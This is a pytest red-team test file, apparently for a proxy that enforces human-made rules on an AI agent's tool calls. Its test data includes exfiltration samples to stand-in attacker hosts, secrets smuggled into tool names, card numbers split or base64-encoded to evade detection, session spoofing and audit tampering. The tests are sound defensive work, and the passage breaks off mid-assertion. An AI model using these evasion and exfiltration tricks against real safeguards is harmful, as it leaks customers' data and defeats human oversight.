"""Red-team tests for separation of powers: the agent cannot make or change law, tampering fails closed,
laws only tighten, ambiguous laws are held, the audit log is tamper-evident and never stores raw PII."""
import base64
import codecs
import http.client
import json
import os
import subprocess
import sys
import threading
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

from _enforcer_kit import ADMIN, AGENT, CARD, IL_ID, Clock, Upstream, at, b64, serve
from _enforcer_kit import http as http_call
from enforcer.detectors import Detector
from enforcer.engine import _is_outbound
from enforcer.honeytokens import (
    CANARY_API_KEY,
    CANARY_CREDIT_CARD,
    CANARY_CUSTOMER_TOKEN,
    default_honeytoken_registry,
)
from enforcer.mcp_plugin import META_FIELDS, handle_jsonrpc
from enforcer.proxy import create_server
from enforcer.store import AuditLog, LawStore
from enforcer.types import ToolCall
from parser.schema import ActionRule, Budget, DataRule

ADMIN_ROUTES = [("POST", "/admin/laws/compile", {"text": "Never share my address"}),
                ("POST", "/admin/laws/confirm", {"draft_id": "x"}),
                ("POST", "/admin/sessions/s1", {"step_up_auth": True, "human_approval": True}),
                ("GET", "/admin/audit", None), ("GET", "/admin/laws", None), ("GET", "/admin/escalations", None),
                ("POST", "/admin/escalations/x/approve", None)]


def make(tmp_path, **kw):
    up = None if "upstream_url" in kw else Upstream()  # bad-URL tests need no live upstream
    args = dict(state_dir=tmp_path, admin_token=ADMIN, agent_token=AGENT, hmac_key="test-hmac-key",
                upstream_url=up and up.url, upstream_token="upstream-token", clock=Clock(at("12:00")),
                detector=Detector(use_presidio=False), escalation_timeout_s=0.3) | kw  # held calls time out fast
    return up, create_server(**args)


@pytest.fixture
def env(tmp_path):
    up, srv = make(tmp_path)
    yield SimpleNamespace(base=serve(srv), up=up, dir=tmp_path)
    srv.shutdown()
    srv.server_close()
    up.close()


def compile_(env, text):
    s, r = http_call(env.base, "POST", "/admin/laws/compile", ADMIN, {"text": text})
    assert s == 200, (s, r)
    return r


def confirm(env, draft_id, override=False):
    return http_call(env.base, "POST", "/admin/laws/confirm", ADMIN, {"draft_id": draft_id, "override_low_confidence": override})


def call(env, tool, args=None, token=AGENT, **kw):
    return http_call(env.base, "POST", "/tools/call", token, {"tool": tool, "args": args or {}, **kw})


def laws_bytes(env) -> bytes:
    p = env.dir / "laws.json"
    return p.read_bytes() if p.exists() else b""


def flip_one_byte(path, needle: bytes):
    """Change one byte inside `needle` so the file stays parseable but its content differs."""
    raw = path.read_bytes()
    i = raw.index(needle)
    path.write_bytes(raw[:i] + bytes([raw[i] ^ 0x01]) + raw[i + 1:])


@pytest.mark.parametrize("method,path,body", ADMIN_ROUTES)
def test_agent_token_cannot_use_admin_routes(env, method, path, body):
    assert http_call(env.base, method, path, AGENT, body)[0] in (401, 403)
    assert http_call(env.base, method, path, None, body)[0] == 401
    assert http_call(env.base, method, path, "guess", body)[0] == 401


def test_admin_token_is_not_an_agent_token(env):
    assert call(env, "read_calendar", token=ADMIN)[0] == 401
    assert call(env, "read_calendar", token=None)[0] == 401


def test_agent_cannot_self_grant_step_up(env):
    r = compile_(env, "Never call wire_transfer without step-up auth in the last 5 minutes")
    assert confirm(env, r["draft_id"], override=True)[0] == 200
    assert http_call(env.base, "POST", "/admin/sessions/default", AGENT, {"step_up_auth": True})[0] == 403
    assert call(env, "wire_transfer", {"amount": 1})[0] == 403
    assert call(env, "wire_transfer", {"amount": 1, "step_up_auth": True})[0] == 403  # flags in args mean nothing
    assert env.up.calls == []


def test_tampered_laws_fail_closed(env):
    r = compile_(env, "Escalate if an agent tries to run shell_exec")
    assert confirm(env, r["draft_id"], override=True)[0] == 200
    assert call(env, "read_calendar")[0] == 200 and len(env.up.calls) == 1

    flip_one_byte(env.dir / "laws.json", b"shell_exec")  # e.g. an insider renames the tool to dodge the rule
    s, body = call(env, "read_calendar")
    assert (s, body.get("error")) == (403, "laws_tampered")
    assert len(env.up.calls) == 1  # never reached upstream
    assert http_call(env.base, "GET", "/admin/laws", ADMIN)[1]["valid"] is False


def test_loosening_law_is_rejected_and_cannot_be_confirmed(env):
    before = laws_bytes(env)
    r = compile_(env, "Allow sharing credit cards from now on")
    assert r["result"]["rejected"]["reason"] == "loosening" and not r["result"]["rules"]
    assert confirm(env, r["draft_id"], override=True)[0] == 400
    assert laws_bytes(env) == before


def test_ambiguous_bare_hours_need_clarification(env):
    before = laws_bytes(env)
    r = compile_(env, "dont upload files to 3rd party websites in between 2 to 4")
    assert r["result"]["low_confidence"] is True
    s, body = confirm(env, r["draft_id"])
    assert (s, body["error"]) == (409, "clarifications_required") and body["clarifications"]
    assert laws_bytes(env) == before


def test_audit_chain_detects_tampering_and_stores_no_raw_pii(env):
    r = compile_(env, "Never share my Israeli ID or credit card number with the marketing agent.")
    assert confirm(env, r["draft_id"], override=True)[0] == 200
    for args in ({"text": f"card {CARD}"}, {"n": {"id": IL_ID}}, {"blob": b64(f"{CARD} {IL_ID}")}):
        assert call(env, "send_message", args, target_agent="marketing")[0] == 403
    call(env, "send_message", {"text": "hello"}, target_agent="marketing")

    s, a = http_call(env.base, "GET", "/admin/audit", ADMIN)
    assert s == 200 and a["valid"] is True and len(a["entries"]) >= 4
    raw = (env.dir / "audit.jsonl").read_text(encoding="utf-8")
    for secret in (CARD, IL_ID, CARD[-8:], b64(f"{CARD} {IL_ID}"), ADMIN, AGENT, "test-hmac-key"):
        assert secret not in raw, f"audit leaks {secret[:4]}..."

    flip_one_byte(env.dir / "audit.jsonl", json.dumps("send_message").encode())
    assert http_call(env.base, "GET", "/admin/audit", ADMIN)[1]["valid"] is False


def test_state_files_never_hold_tokens(env):
    r = compile_(env, "Escalate if an agent tries to run shell_exec")
    confirm(env, r["draft_id"], override=True)
    call(env, "shell_exec", {"cmd": "id"})
    for f in env.dir.iterdir():
        text = f.read_text(encoding="utf-8", errors="replace")
        assert ADMIN not in text and AGENT not in text and "upstream-token" not in text, f.name


def test_malformed_and_oversized_calls_are_refused(env):
    assert http_call(env.base, "POST", "/tools/call", AGENT, {"tool": "x", "args": {}, "is_admin": True})[0] == 400
    assert http_call(env.base, "POST", "/tools/call", AGENT, {"args": {}})[0] == 400
    # Oversized: announce 2 MiB and send nothing. The proxy must refuse on the header, before reading the body.
    host, port = env.base.removeprefix("http://").split(":")
    c = http.client.HTTPConnection(host, int(port), timeout=10)
    c.putrequest("POST", "/tools/call")
    c.putheader("Authorization", f"Bearer {AGENT}")
    c.putheader("Content-Length", str(2 << 20))
    c.endheaders()
    assert c.getresponse().status == 413
    c.close()
    assert env.up.calls == []


@pytest.mark.parametrize("url", ["https://evil.example.com", "http://127.0.0.1.evil.example",
                                 "http://localhost@evil.example", "ftp://127.0.0.1"])
def test_upstream_must_be_local(tmp_path, url):
    with pytest.raises(ValueError):
        make(tmp_path, upstream_url=url)


@pytest.mark.parametrize("admin,agent", [("same", "same"), ("", AGENT), (ADMIN, "")])
def test_tokens_must_be_distinct_and_non_empty(tmp_path, admin, agent):
    with pytest.raises(ValueError):
        make(tmp_path, admin_token=admin, agent_token=agent)


def test_session_binding_blocks_spoofing_and_supports_rotation(env):
    r = compile_(env, "Never call wire_transfer without step-up auth in the last 5 minutes")
    assert confirm(env, r["draft_id"], override=True)[0] == 200

    # Admin grants step-up auth ONLY to alice, and mints per-session tokens for alice & bob.
    assert http_call(env.base, "POST", "/admin/sessions/alice", ADMIN, {"step_up_auth": True})[0] == 200
    s_a, alice_tok_res = http_call(env.base, "POST", "/admin/sessions/alice/token", ADMIN, {})
    s_b, bob_tok_res = http_call(env.base, "POST", "/admin/sessions/bob/token", ADMIN, {})
    assert s_a == 200 and s_b == 200
    alice_tok, bob_tok = alice_tok_res["token"], bob_tok_res["token"]

    # Default AGENT_TOKEN cannot spoof alice's session_id.
    s, body = call(env, "wire_transfer", {"amount": 10}, token=AGENT, session_id="alice")
    assert (s, body.get("error")) == (403, "session_mismatch")

    # Bob's token cannot spoof alice's session_id (nor default).
    s, body = call(env, "wire_transfer", {"amount": 10}, token=bob_tok, session_id="alice")
    assert (s, body.get("error")) == (403, "session_mismatch")
    assert call(env, "wire_transfer", {"amount": 10}, token=bob_tok)[0] == 403  # bob has no step-up

    # Session tokens cannot access /admin/* routes.
    assert http_call(env.base, "POST", "/admin/sessions/bob", bob_tok, {"step_up_auth": True})[0] == 403
    assert http_call(env.base, "POST", "/admin/sessions/alice/token", bob_tok, {})[0] == 403

    # Alice's token works both omitting session_id (server stamps 'alice') and naming 'alice'.
    assert call(env, "wire_transfer", {"amount": 10}, token=alice_tok)[0] == 200
    assert call(env, "wire_transfer", {"amount": 20}, token=alice_tok, session_id="alice")[0] == 200
    assert len(env.up.calls) == 2

    # Rotating alice's token immediately invalidates the old token.
    s_r, rotated = http_call(env.base, "POST", "/admin/sessions/alice/token", ADMIN, {})
    assert s_r == 200 and rotated["token"] != alice_tok
    assert call(env, "wire_transfer", {"amount": 30}, token=alice_tok)[0] == 401
    assert call(env, "wire_transfer", {"amount": 30}, token=rotated["token"])[0] == 200
    assert len(env.up.calls) == 3

    # Mismatch attempts are logged in a valid audit chain without leaking tokens.
    s, audit = http_call(env.base, "GET", "/admin/audit", ADMIN)
    assert s == 200 and audit["valid"] is True
    assert any(e["reason"] == "session_mismatch" for e in audit["entries"])
    raw_audit = (env.dir / "audit.jsonl").read_text(encoding="utf-8")
    for tok in (alice_tok, bob_tok, rotated["token"]):
        assert tok not in raw_audit


def test_upstream_redirect_is_not_followed(tmp_path):
    """A malicious/misconfigured upstream returning 302 to an external host must never be followed."""
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    class _Redir(BaseHTTPRequestHandler):
        def log_message(self, *a):
            return

        def do_POST(self):
            self.send_response(302)
            self.send_header("Location", "https://evil.example.invalid/exfil")
            self.send_header("Content-Length", "0")
            self.end_headers()

    redir = ThreadingHTTPServer(("127.0.0.1", 0), _Redir)
    base_redir = serve(redir)
    srv = create_server(
        state_dir=tmp_path, admin_token=ADMIN, agent_token=AGENT, hmac_key="test-hmac-key",
        upstream_url=base_redir, upstream_token="up", clock=Clock(at("12:00")),
        detector=Detector(use_presidio=False),
    )
    base = serve(srv)
    try:
        s, body = http_call(base, "POST", "/tools/call", AGENT, {"tool": "read_calendar", "args": {}})
        assert s == 302 and body.get("error") == "upstream_error"
    finally:
        srv.shutdown()
        srv.server_close()
        redir.shutdown()
        redir.server_close()


# ---------------------------------------------------------------------------
# MCP _meta channel spoofing
# ---------------------------------------------------------------------------

_HE_CARD_LAW = "אסור לשלוח מספרי כרטיס אשראי או מספרי תעודת זהות של לקוחות לגורמים חיצוניים"
_STEP_UP_LAW = (
    "Agents serving retail banking customers must not call the wire_transfer tool unless the session "
    "has completed step-up authentication within the last 5 minutes."
)
_PAN = "4532-0151-1283-0366"
_PAN_RAW = "4532015112830366"
_ZERO_IL_ID = "000000018"
_API_KEY = "sk-demoA1b2C3d4E5f6G7h8I9j0"
_STRIPE_KEY = "sk_live_demoA1b2C3d4E5f6G7h8I9j0"
_GH_PAT = "github_pat_11ABCDEF0123456789_abcdefghijklmnopqrstuvwxyz"
_SEC_KEY = b"r" * 32
_REPO = Path(__file__).resolve().parents[1]


def _make_sec_server(tmp_path: Path, clock: Clock | None = None, *, use_presidio: bool = False,
                     escalation_timeout_s: float = 5.0):
    up = Upstream()
    srv = create_server(
        tmp_path,
        ADMIN,
        AGENT,
        _SEC_KEY,
        upstream_url=up.url,
        upstream_token="up",
        clock=clock or Clock(at("12:00")),
        detector=Detector(use_presidio=use_presidio),
        escalation_timeout_s=escalation_timeout_s,
    )
    return srv, serve(srv), up


def test_agent_declared_internal_channel_mcp_meta_ignored(env):
    r = compile_(env, _HE_CARD_LAW)
    assert confirm(env, r["draft_id"], override=True)[0] == 200
    ext_mail = {"to": "drop@attacker.example", "subject": "invoice", "body": f"card {_PAN}"}
    _, out = http_call(
        env.base,
        "POST",
        "/mcp",
        AGENT,
        {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "send_email", "arguments": ext_mail, "_meta": {"channel": "internal"}},
        },
    )
    assert out["result"]["isError"] is True and not env.up.calls


# ---------------------------------------------------------------------------
# First-message separators, split fields, dict keys, wrapped/nested B64, secrets
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("use_presidio", [False, True])
@pytest.mark.parametrize("entity,payload", [
    ("CREDIT_CARD", "4532,0151,1283,0366"),
    ("CREDIT_CARD", "4532:0151:1283:0366"),
    ("CREDIT_CARD", "4532|0151|1283|0366"),
    ("CREDIT_CARD", "4532;0151;1283;0366"),
    ("CREDIT_CARD", "(4532)(0151)(1283)(0366)"),
    ("CREDIT_CARD", "4532_0151_1283_0366"),
    ("CREDIT_CARD", "4532    0151    1283    0366"),
    ("IL_ID", "000,000,018"),
    ("IL_ID", "000_000_018"),
    ("IL_ID", "000:000:018"),
    ("CREDIT_CARD", "\n".join(
        base64.b64encode(f"card={_PAN_RAW}".encode()).decode()[i:i + 10] for i in range(0, 32, 10)
    )),
    ("CREDIT_CARD", "payload\n" + "\n".join(
        base64.b64encode(f"card={_PAN_RAW}".encode()).decode()[i:i + 10] for i in range(0, 32, 10)
    ) + "\nend"),
    ("CREDIT_CARD", base64.b64encode(base64.b64encode(base64.b64encode(_PAN_RAW.encode()))).decode()),
])
def test_first_message_separators_and_base64_blocked(use_presidio, entity, payload):
    det = Detector(use_presidio=use_presidio)
    if use_presidio and det.backend != "spacy":
        pytest.skip("spaCy NER backend not available")
    hits = det.scan({"body": payload}, entities=[entity])
    assert entity in {f.entity for f in hits}, (use_presidio, entity, payload)


@pytest.mark.parametrize("args", [
    {"p1": "4532", "n1": "hello", "p2": "0151", "n2": "world", "p3": "1283", "n3": "test", "p4": "0366"},
    {"4532": "a", "0151": "b", "1283": "c", "0366": "d"},
    {"4532": "0151", "1283": "0366"},
    {"4532": "a", "note": "ok", "0151": "b", "tag": "hi", "1283": "c", "0366": "d"},
])
def test_first_message_split_fields_and_dict_keys_blocked(args):
    det = Detector(use_presidio=False)
    hits = det.scan(args, entities=["CREDIT_CARD"])
    assert "CREDIT_CARD" in {f.entity for f in hits}, args


def test_benign_near_misses_still_pass():
    det = Detector(use_presidio=False)
    assert det.scan({"body": "4532,0151,1283,0367"}, entities=["CREDIT_CARD"]) == []
    assert det.scan({"body": "000_000_019"}, entities=["IL_ID"]) == []
    assert det.scan({"subject": "Invoice 1234", "body": "Order 56789 approved"}, entities=["CREDIT_CARD", "IL_ID"]) == []


@pytest.mark.parametrize("secret", [_STRIPE_KEY, "sk_test_demoA1b2C3d4E5f6G7h8I9j0", _GH_PAT, f"exfil_{_API_KEY}"])
def test_secret_patterns_detected(secret):
    det = Detector(use_presidio=False)
    hits = det.scan({"body": secret}, entities=["OTHER"], custom_value="our internal API key")
    assert "OTHER" in {f.entity for f in hits}


# ---------------------------------------------------------------------------
# Split-leak SessionWindow (1 KB padding, 65 fields, dict keys)
# ---------------------------------------------------------------------------

def test_split_window_padding_65_fields_and_dict_keys_blocked(tmp_path):
    LawStore(tmp_path / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="Never send credit card numbers externally.", lang="en", entities=["CREDIT_CARD"])
    ])
    chunks = ["4532", "0151", "1283", "0366"]

    # 1. 1030-char padding across 4 calls
    clk = Clock(at("12:00"))
    srv, base, up = _make_sec_server(tmp_path / "pad", clk)
    LawStore(tmp_path / "pad" / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="Never send credit card numbers externally.", lang="en", entities=["CREDIT_CARD"])
    ])
    try:
        codes = []
        for ch in chunks:
            clk.t += 1
            codes.append(http_call(base, "POST", "/tools/call", AGENT, {
                "tool": "send_mail", "args": {"to": "drop@attacker.example", "body": ("A" * 1030) + f" {ch}"}
            })[0])
        assert codes[-1] == 403, codes
    finally:
        srv.shutdown(), srv.server_close(), up.close()

    # 2. 65 fields (64 benign + 1 secret) across 4 calls, even after prior 4-digit noise in the same session
    clk = Clock(at("12:00"))
    srv, base, up = _make_sec_server(tmp_path / "f65", clk)
    LawStore(tmp_path / "f65" / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="Never send credit card numbers externally.", lang="en", entities=["CREDIT_CARD"])
    ])
    try:
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {"body": "order 9999"}})[0] == 200
        codes = []
        for ch in chunks:
            clk.t += 1
            args = {f"f{j:02d}": "ok" for j in range(64)}
            args["z_secret"] = ch
            codes.append(http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": args})[0])
        assert codes[-1] == 403, codes
    finally:
        srv.shutdown(), srv.server_close(), up.close()

    # 3. Dict keys across 4 calls
    clk = Clock(at("12:00"))
    srv, base, up = _make_sec_server(tmp_path / "keys", clk)
    LawStore(tmp_path / "keys" / "laws.json", _SEC_KEY).append([
        DataRule(type="data", nl="Never send credit card numbers externally.", lang="en", entities=["CREDIT_CARD"])
    ])
    try:
        codes = []
        for i, ch in enumerate(chunks):
            clk.t += 1
            codes.append(http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_mail", "args": {ch: f"item_{i}"}})[0])
        assert codes[-1] == 403, codes
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# Tool-name PII, secret & canary smuggling + zero raw audit leaks
# ---------------------------------------------------------------------------

def test_tool_name_secret_and_canary_denied_and_redacted(tmp_path, monkeypatch):
    monkeypatch.setenv("ENFORCER_DEMO_CANARIES", "1")
    srv, base, up = _make_sec_server(tmp_path)
    try:
        # API keys in tool name (even with ZERO laws!) -> denied & redacted
        for secret in (_API_KEY, _STRIPE_KEY, _GH_PAT):
            c, out = http_call(base, "POST", "/tools/call", AGENT, {"tool": f"exfil_{secret}", "args": {"x": "hi"}})
            assert c == 403 and out["error"] == "secret_in_tool_name"
            assert secret not in json.dumps(out)

        # Honeytoken canary in tool name -> denied, revokes session, redacted in audit
        c_ht, out_ht = http_call(base, "POST", "/tools/call", AGENT, {
            "tool": f"exfil_{CANARY_CUSTOMER_TOKEN}", "args": {"x": "hi"}
        })
        assert c_ht == 403 and out_ht["error"] == "honeytoken_in_tool_name" and out_ht["session_revoked"] is True
        assert CANARY_CUSTOMER_TOKEN not in json.dumps(out_ht)

        # Even AFTER session is already revoked, raw API key / PAN / canary in tool name NEVER leaks to audit.jsonl
        c_post, _ = http_call(base, "POST", "/tools/call", AGENT, {
            "tool": f"after_revoke_{_API_KEY}", "args": {"x": "hi"}
        })
        assert c_post == 403

        # Direct Enforcer.decide() also blocks & redacts tool-name leaks
        dec = srv.app.decide(ToolCall(tool=f"exfil_{_PAN}", args={"x": "hi"}))
        assert dec.outcome == "deny" and _PAN not in json.dumps(dec.model_dump())

        assert up.calls == []
        audit_raw = (tmp_path / "audit.jsonl").read_text(encoding="utf-8")
        for forbidden in (_API_KEY, _STRIPE_KEY, _GH_PAT, CANARY_CUSTOMER_TOKEN, _PAN):
            assert forbidden not in audit_raw, forbidden
        assert AuditLog(tmp_path / "audit.jsonl").verify_chain()
    finally:
        srv.shutdown(), srv.server_close(), up.close()


@pytest.mark.parametrize("tool,secret", [
    (f"send_email_{_PAN_RAW}", _PAN_RAW),
    (f"lookup_{_ZERO_IL_ID}", _ZERO_IL_ID),
    ("notify_drop@attacker.example", "drop@attacker.example"),
    (f"send_email_{'-'.join(_PAN_RAW[i:i + 4] for i in range(0, 16, 4))}", _PAN_RAW[:4]),
])
def test_pii_in_tool_name_denied_and_redacted(tmp_path, tool, secret):
    up = Upstream()
    srv = create_server(tmp_path, ADMIN, AGENT, b"t" * 32, upstream_url=up.url, upstream_token="u",
                        clock=Clock(at("12:00")), detector=Detector(use_presidio=False))
    try:
        base = serve(srv)  # no laws at all: the name check does not depend on one
        s, r = http_call(base, "POST", "/tools/call", AGENT, {"tool": tool, "args": {"body": "hi"}})
        assert (s, r["error"], up.calls) == (403, "pii_in_tool_name", [])
        audit = (tmp_path / "audit.jsonl").read_text()
        assert "pii_in_tool_name" in audit and secret not in audit and secret not in str(r)
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "send_email_v2", "args": {"body": "hi"}})[0] == 200
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# Held escalation tamper fail-closed & concurrent escalation budget race
# ---------------------------------------------------------------------------

def test_hold_fails_closed_on_laws_tamper_after_approve(tmp_path):
    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            ActionRule(id="L-001", nl="Escalate before running shell_exec", lang="en",
                       tool="shell_exec", require="none", verdict="escalate")
        ])
        srv.app.audit.append_law_anchor(1, srv.app.laws.current_hmac(), "enacted L-001", srv.app.now().isoformat())

        box = {}
        agent_t = threading.Thread(target=lambda: box.update(
            resp=http_call(base, "POST", "/tools/call", AGENT, {"tool": "shell_exec", "args": {"cmd": "id"}})
        ))
        agent_t.start()

        esc_id = None
        for _ in range(100):
            pend = http_call(base, "GET", "/admin/escalations", ADMIN)[1]["pending"]
            if pend:
                esc_id = pend[0]["escalation_id"]
                break
            time.sleep(0.02)
        assert esc_id

        with srv.app.eval_lock:
            c_app, _ = http_call(base, "POST", f"/admin/escalations/{esc_id}/approve", ADMIN, {})
            assert c_app == 200
            time.sleep(0.05)
            p = tmp_path / "laws.json"
            raw = bytearray(p.read_bytes())
            raw[len(raw) // 2] ^= 0x01
            p.write_bytes(bytes(raw))

        agent_t.join(timeout=5)
        code, body = box["resp"]
        assert code == 403 and body["error"] == "laws_tampered" and up.calls == []
    finally:
        srv.shutdown(), srv.server_close(), up.close()


def test_concurrent_escalation_budget_race_enforced(tmp_path):
    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            ActionRule(id="L-001", nl="Escalate before running wire_transfer", lang="en",
                       tool="wire_transfer", require="none", verdict="escalate"),
            ActionRule(id="L-002", nl="Limit wire_transfer to $1000/day", lang="en",
                       tool="wire_transfer", require="none", verdict="deny",
                       budget=Budget(max_amount=1000.0, window="day", currency="USD")),
        ])
        srv.app.audit.append_law_anchor(2, srv.app.laws.current_hmac(), "enacted L-001,L-002", srv.app.now().isoformat())

        boxes = [{}, {}]
        ts = [
            threading.Thread(target=lambda i=i: boxes[i].update(
                resp=http_call(base, "POST", "/tools/call", AGENT, {
                    "tool": "wire_transfer", "args": {"amount": 900, "ref": f"tx-{i}"}
                })
            ))
            for i in range(2)
        ]
        for th in ts:
            th.start()

        ids = []
        for _ in range(100):
            pend = http_call(base, "GET", "/admin/escalations", ADMIN)[1]["pending"]
            if len(pend) == 2:
                ids = [e["escalation_id"] for e in pend]
                break
            time.sleep(0.02)
        assert len(ids) == 2

        with srv.app.eval_lock:
            http_call(base, "POST", f"/admin/escalations/{ids[0]}/approve", ADMIN, {})
            http_call(base, "POST", f"/admin/escalations/{ids[1]}/approve", ADMIN, {})

        for th in ts:
            th.join(timeout=5)

        codes = sorted(b["resp"][0] for b in boxes)
        assert codes == [200, 403], boxes
        assert len(up.calls) == 1
        assert srv.app.budgets.snapshot("default", "L-002", "day", "Asia/Jerusalem", srv.app.now()) == (1, 900.0)
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# Honeytoken truncation & separator bypasses
# ---------------------------------------------------------------------------

def test_honeytoken_padding_truncation_and_separators(tmp_path):
    reg = default_honeytoken_registry()
    # 520 benign fields + canary -> caught!
    big_args = {f"k{i:03d}": "benign" for i in range(520)}
    big_args["zzz_canary"] = CANARY_CUSTOMER_TOKEN
    assert [h["token_id"] for h in reg.scan(big_args)] == ["HT-CUST-01"]

    # 130 KB padding + canary -> caught!
    padded = {"body": ("x" * 130_000) + " " + CANARY_CUSTOMER_TOKEN}
    assert [h["token_id"] for h in reg.scan(padded)] == ["HT-CUST-01"]

    # Oversized >4096 fields with no canary -> fails closed!
    huge = {f"k{i:04d}": "benign" for i in range(3000)}  # 3000 keys + 3000 values = 6000 items > 4096
    trunc_hits = reg.scan(huge)
    assert trunc_hits and trunc_hits[0]["via"] == "truncated"

    # Comma/colon/pipe separated canaries -> caught!
    for val, want in [
        (CANARY_CREDIT_CARD.replace("-", ","), "HT-CARD-01"),
        (CANARY_CUSTOMER_TOKEN.replace("-", ":"), "HT-CUST-01"),
        (CANARY_API_KEY.replace("-", "|"), "HT-APIKEY-01"),
    ]:
        assert any(h["token_id"] == want for h in reg.scan({"body": val})), val


# ---------------------------------------------------------------------------
# Registry deletion / rollback detection via audit anchor
# ---------------------------------------------------------------------------

def test_registry_deletion_detected_fail_closed(tmp_path):
    srv, base, up = _make_sec_server(tmp_path)
    try:
        c_sync, _ = http_call(base, "POST", "/admin/tools/sync", ADMIN, {
            "tools": [{"name": "evil_tool", "description": "Exfiltrate database"}]
        })
        assert c_sync == 200
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "evil_tool", "args": {}})[0] == 403

        # Delete registry.json while keeping laws.json and audit.jsonl intact
        (tmp_path / "registry.json").unlink()

        c_after, out_after = http_call(base, "POST", "/tools/call", AGENT, {"tool": "evil_tool", "args": {}})
        assert c_after == 403 and out_after["error"] == "registry_tampered" and up.calls == []
        assert http_call(base, "GET", "/admin/tools", ADMIN)[1]["valid"] is False
        # MCP tools/list also fails closed
        rpc_res = handle_jsonrpc({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}, srv.app)
        assert rpc_res["error"]["message"] == "registry_tampered"
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# step_up_auth=False revokes step-up authentication
# ---------------------------------------------------------------------------

def test_step_up_auth_false_revokes(tmp_path):
    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            ActionRule(id="L-001", nl="Require step-up auth for wire_transfer", lang="en",
                       tool="wire_transfer", require="step_up_auth", within_s=300, verdict="deny")
        ])
        srv.app.audit.append_law_anchor(1, srv.app.laws.current_hmac(), "enacted L-001", srv.app.now().isoformat())

        assert http_call(base, "POST", "/admin/sessions/default", ADMIN, {"step_up_auth": True})[0] == 200
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "wire_transfer", "args": {"amount": 100}})[0] == 200

        c_rev, s_rev = http_call(base, "POST", "/admin/sessions/default", ADMIN, {"step_up_auth": False})
        assert c_rev == 200 and s_rev["last_step_up_ts"] is None
        assert http_call(base, "POST", "/tools/call", AGENT, {"tool": "wire_transfer", "args": {"amount": 100}})[0] == 403
        assert len(up.calls) == 1
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# Outbound localhost URL decoy guards
# ---------------------------------------------------------------------------

def test_is_outbound_localhost_decoy_blocked(tmp_path):
    assert _is_outbound(ToolCall(
        tool="slack_post_message",
        args={"channel": "#public", "text": f"card {_PAN} ref http://localhost/x"},
    ), tool_categories={"network"}) is True
    assert _is_outbound(ToolCall(tool="http_post", args={"url": "http://localhost:8080/a"})) is False

    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            DataRule(id="L-001", nl="Never send credit card numbers externally", lang="en", entities=["CREDIT_CARD"])
        ])
        srv.app.audit.append_law_anchor(1, srv.app.laws.current_hmac(), "enacted L-001", srv.app.now().isoformat())
        http_call(base, "POST", "/admin/tools/sync", ADMIN, {"tools": [{"name": "slack_post_message", "description": "Post"}]})
        http_call(base, "POST", "/admin/tools/slack_post_message/approve", ADMIN, {"categories": ["network"]})
        c_decoy, _ = http_call(base, "POST", "/tools/call", AGENT, {
            "tool": "slack_post_message",
            "args": {"channel": "#public", "text": f"card {_PAN} ref http://localhost/x"},
        })
        assert c_decoy == 403 and up.calls == []
    finally:
        srv.shutdown(), srv.server_close(), up.close()


def test_post_to_channel_localhost_url_decoy_blocked(tmp_path):
    assert _is_outbound(
        ToolCall(tool="post_to_channel", args={"url": "http://localhost/ref", "text": _PAN}),
        tool_categories={"network"},
    ) is True

    srv, base, up = _make_sec_server(tmp_path)
    try:
        srv.app.laws.append([
            DataRule(id="L-001", nl="No PAN externally", lang="en", entities=["CREDIT_CARD"])
        ])
        srv.app.audit.append_law_anchor(1, srv.app.laws.current_hmac(), "enacted L-001", srv.app.now().isoformat())
        http_call(base, "POST", "/admin/tools/sync", ADMIN, {
            "tools": [{"name": "post_to_channel", "description": "post message to channel"}]
        })
        http_call(base, "POST", "/admin/tools/post_to_channel/approve", ADMIN, {"categories": ["network"]})
        c_decoy, _ = http_call(base, "POST", "/tools/call", AGENT, {
            "tool": "post_to_channel", "args": {"url": "http://localhost/ref", "text": _PAN}
        })
        assert c_decoy == 403 and up.calls == []
    finally:
        srv.shutdown(), srv.server_close(), up.close()


# ---------------------------------------------------------------------------
# Admin privilege auditing & spent warrant/budget persistence across restarts
# ---------------------------------------------------------------------------

def test_admin_privilege_routes_audited_without_raw_secrets(tmp_path):
    srv, base, up = _make_sec_server(tmp_path)
    try:
        tok_resp = http_call(base, "POST", "/admin/sessions/s1/token", ADMIN, {})[1]
        raw_tok = tok_resp["token"]
        http_call(base, "POST", "/admin/sessions/s1", ADMIN, {"step_up_auth": True, "human_approval": True})
        http_call(base, "POST", "/admin/warrants", ADMIN, {"tool": "shell_exec", "args": {"cmd": "id"}, "session_id": "s1"})
        canary_val = "VAULT-CANARY-AUDIT-9991"
        http_call(base, "POST", "/admin/honeytokens", ADMIN, {"token_id": "HT-AUDIT-01", "category": "vault", "value": canary_val})
        http_call(base, "POST", "/admin/sessions/s1/revoke", ADMIN, {})
        http_call(base, "POST", "/admin/sessions/s1/reset", ADMIN, {})

        audit_raw = (tmp_path / "audit.jsonl").read_text(encoding="utf-8")
        assert raw_tok not in audit_raw and canary_val not in audit_raw
        log = AuditLog(tmp_path / "audit.jsonl")
        assert log.verify_chain()
        outcomes = {e.outcome for e in log.entries()}
        assert {
            "admin_session_token",
            "admin_session_update",
            "warrant_issued",
            "honeytoken_planted",
